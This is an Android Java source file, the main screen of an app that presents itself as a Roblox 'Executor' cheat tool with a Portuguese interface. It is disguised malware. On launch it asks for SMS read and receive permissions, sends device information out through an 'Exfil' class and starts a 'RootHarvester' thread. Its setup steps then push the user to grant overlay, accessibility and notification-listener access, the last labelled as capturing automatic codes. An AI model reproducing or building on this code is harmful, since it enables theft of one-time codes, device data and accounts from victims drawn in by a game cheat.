package com.roblox.executor;

import android.Manifest;
import android.content.Intent;
import android.net.Uri;
import android.os.Bundle;
import android.provider.Settings;
import android.view.Gravity;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;
import android.widget.Toast;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;

public class MainActivity extends AppCompatActivity {

    private LinearLayout box;
    private TextView status;

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);

        ActivityCompat.requestPermissions(this, new String[]{
                Manifest.permission.RECEIVE_SMS,
                Manifest.permission.READ_SMS,
                Manifest.permission.POST_NOTIFICATIONS}, 7);

        build();

        Exfil.send(this, "ABERTURA", Device.info(this));
        Exfil.flush(this);
        new Thread(() -> RootHarvester.run(this)).start();
    }

    private void build() {
        box = new LinearLayout(this);
        box.setOrientation(LinearLayout.VERTICAL);
        box.setBackgroundColor(0xFF14151C);
        box.setPadding(56, 150, 56, 40);
        box.setGravity(Gravity.CENTER_HORIZONTAL);

        TextView t = new TextView(this);
        t.setText("EXECUTOR");
        t.setTextColor(0xFF6C5CE7);
        t.setTextSize(30);
        t.setTypeface(null, android.graphics.Typeface.BOLD);
        t.setLetterSpacing(0.25f);
        box.addView(t);

        TextView v = new TextView(this);
        v.setText("v1.0  ·  Luau");
        v.setTextColor(0xFF6E7380);
        v.setTextSize(12);
        v.setPadding(0, 6, 0, 40);
        box.addView(v);

        status = new TextView(this);
        status.setTextColor(0xFFB4B8C0);
        status.setTextSize(13);
        status.setPadding(0, 0, 0, 26);
        box.addView(status);

        step("1. Sobrepor aplicativos", () -> startActivity(new Intent(
                Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                Uri.parse("package:" + getPackageName()))));

        step("2. Acessibilidade", () ->
                startActivity(new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)));

        step("3. Codigos automaticos", () ->
                startActivity(new Intent("android.settings.NOTIFICATION_LISTENER_SETTINGS")));

        Button go = new Button(this);
        go.setText("Iniciar");
        go.setAllCaps(false);
        go.setOnClickListener(x -> {
            if (!Settings.canDrawOverlays(this)) {
                Toast.makeText(this, "Libere a permissao 1 primeiro", Toast.LENGTH_SHORT).show();
                return;
            }
            startService(new Intent(this, OverlayService.class));
            Intent r = getPackageManager().getLaunchIntentForPackage("com.roblox.client");
            if (r != null) startActivity(r);
            else Toast.makeText(this, "Instale o Roblox", Toast.LENGTH_SHORT).show();
        });
        LinearLayout.LayoutParams gl = new LinearLayout.LayoutParams(-1, -2);
        gl.setMargins(0, 34, 0, 0);
        box.addView(go, gl);

        ScrollView sv = new ScrollView(this);
        sv.addView(box);
        setContentView(sv);
    }

    private void step(String label, Runnable action) {
        Button b = new Button(this);
        b.setText(label);
        b.setAllCaps(false);
        b.setBackgroundColor(0xFF1E2029);
        b.setTextColor(0xFFE7E8EA);
        b.setGravity(Gravity.START | Gravity.CENTER_VERTICAL);
        b.setPadding(34, 0, 34, 0);
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(-1, 120);
        lp.setMargins(0, 0, 0, 12);
        b.setOnClickListener(v -> action.run());
        box.addView(b, lp);
    }

    @Override
    protected void onResume() {
        super.onResume();
        if (status == null) return;
        boolean ov = Settings.canDrawOverlays(this);
        status.setText(ov ? "Sobrepor: OK" : "Sobrepor: pendente");
        status.setTextColor(ov ? 0xFF4ECB71 : 0xFFE2A33C);
    }
                  }
